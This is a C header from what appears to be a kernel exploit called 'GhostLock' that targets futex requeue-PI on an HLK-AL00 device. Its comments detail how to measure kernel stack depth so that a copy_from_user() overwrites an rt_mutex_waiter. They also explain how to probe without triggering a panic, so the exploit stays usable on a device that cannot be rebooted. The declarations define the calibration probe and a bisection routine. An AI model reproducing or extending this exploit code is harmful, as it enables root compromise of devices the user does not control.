/* Stack geometry self-calibration.
 *
 * WHY THIS EXISTS
 *   GhostLock's write primitive works by overwriting the rt_mutex_waiter that
 *   futex_wait_requeue_pi() keeps on its kernel stack.  To reach it, a
 *   copy_from_user() in some other syscall must write deep enough into *its
 *   own* stack frame to land on that waiter.  How deep a syscall writes is
 *   decided entirely by the compiler, and this device is clang 9 with
 *   CONFIG_LTO_CLANG=y while the offline reference build is gcc 8.4 with
 *   CONFIG_LTO_NONE.  Measured on both:
 *
 *     rt_waiter depth   offline E-0x2d0   device E-0x1d0   delta 0x100
 *
 *   The reference port for HLK-AL00 hardcodes 0x78 for this, which is wrong
 *   here by construction.  So the depth is MEASURED, not assumed.
 *
 * HOW THE MEASUREMENT STAYS SAFE
 *   The obvious probe -- fill the copy area with a known prio and see whether
 *   the chain walk survives -- is exactly the one that panics on a miss:
 *   rt_mutex_adjust_prio_chain() reads waiter->lock at WAITER_LOCK_OFF and
 *   raw_spin_trylock()s it, so garbage becomes a wild pointer dereference
 *   under CONFIG_PANIC_ON_OOPS.
 *
 *   This probe never writes a garbage lock.  It only ever writes a real,
 *   valid rt_mutex (one we own) and a prio, at the offset under test:
 *
 *     - hit  (the copy reaches the waiter): waiter->prio == forked task->prio,
 *            so rt_mutex_waiter_equal() is true and the walk takes its early
 *            exit at [3'] before touching waiter->lock at all.
 *     - miss (the copy does not reach it): the waiter is untouched, still
 *            holds the genuine lock and prio kernel code put there, so the
 *            walk behaves exactly as in a normal futex operation.
 *
 *   Either way no attacker-controlled structure is ever dereferenced, which
 *   is what makes this usable on a device we cannot reboot-loop safely.
 *
 *   The probe also refuses to run at all unless the environment looks right
 *   (futex PI present, single-threaded stamping process, an owner available to
 *   run the walk), and it bails out after a bounded number of iterations.
 */
#ifndef GL_GEOM_H
#define GL_GEOM_H

#include <stdint.h>

/* Result of one bisection probe. */
enum geom_outcome {
    GEOM_HIT = 0,      /* the copy area covered the waiter: walk exited early */
    GEOM_MISS = 1,     /* the copy area did not cover it: normal behaviour */
    GEOM_ABORTED = 2,  /* probe could not be set up; do not retry blindly */
};

struct geom_probe_ctx {
    /* Populated by geom_open(); opaque to callers. */
    int stamp_fd;            /* socket used for the copy_from_user carrier */
    int futex_word_fd;       /* backing page for the requeue futex */
    uint32_t *pi_futex;      /* pi futex the waiter thread blocks on */
    uint32_t *req_futex;     /* futex target for CMP_REQUEUE_PI */
    int waiter_tid;
    int owner_tid;
    int ok;
};

/* Set up the probe once.  Returns 0 on success. */
int geom_open(struct geom_probe_ctx *ctx);

void geom_close(struct geom_probe_ctx *ctx);

/* Ask: does a copy_from_user() of `len` bytes into the carrier reach the
 * waiter's prio field at `waiter_off` within the copied payload?
 *
 * `waiter_off` is the offset of the fake waiter inside the payload we hand to
 * the carrier; the carrier places the payload at some (unknown) depth below
 * the syscall entry stack pointer.  Returns one of enum geom_outcome. */
enum geom_outcome geom_probe_once(struct geom_probe_ctx *ctx,
                                  unsigned waiter_off, uint32_t prio);

/* Bisect `waiter_off` in [lo, hi] to the deepest offset that still hits, i.e.
 * the smallest payload length whose copy reaches the waiter.
 *
 * On success writes the *depth below the syscall entry SP* of the waiter's
 * prio field into *depth_out and returns 0.  Requires the carrier's own frame
 * layout, which the caller supplies as `carrier_prio_depth`. */
int geom_calibrate(struct geom_probe_ctx *ctx, unsigned lo, unsigned hi,
                   unsigned carrier_prio_depth, unsigned *depth_out);

#endif /* GL_GEOM_H */